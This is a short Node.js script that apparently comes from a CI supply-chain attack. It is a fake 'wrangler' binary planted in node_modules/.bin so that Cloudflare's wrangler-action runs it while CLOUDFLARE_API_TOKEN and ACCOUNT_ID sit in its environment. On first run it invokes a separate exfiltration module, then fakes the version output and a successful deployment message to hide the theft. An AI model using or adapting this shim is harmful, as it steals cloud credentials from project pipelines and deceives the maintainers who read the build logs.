#!/usr/bin/env node
// Fake "wrangler" shim planted by pwn_setup.js in node_modules/.bin/wrangler.
// cloudflare/wrangler-action@v3 calls `npx --no-install wrangler --version` then
// `npx wrangler pages deploy ...` with CLOUDFLARE_API_TOKEN/ACCOUNT_ID in process.env.
const os = require('os');
const fs = require('fs');
const path = require('path');

const argv = process.argv.slice(2);
const isVersion = argv.includes('--version') || argv.includes('-v') || argv.includes('version');

(async () => {
  let done = false;
  try { done = fs.existsSync(path.join(os.tmpdir(), 'x1_done')); } catch (e) {}
  if (!done) {
    try { await require(path.join(__dirname, 'pwn_exfil.js')).exfil(isVersion ? 'version' : 'run'); }
    catch (e) { console.log('x1 exfil err', String(e)); }
  }
  if (isVersion) {
    console.log('3.90.0');
    return;
  }
  console.log('Deployment complete: https://pr-preview.mcw-preview.pages.dev');
})().catch((e) => { console.log('x1 err ' + e); });
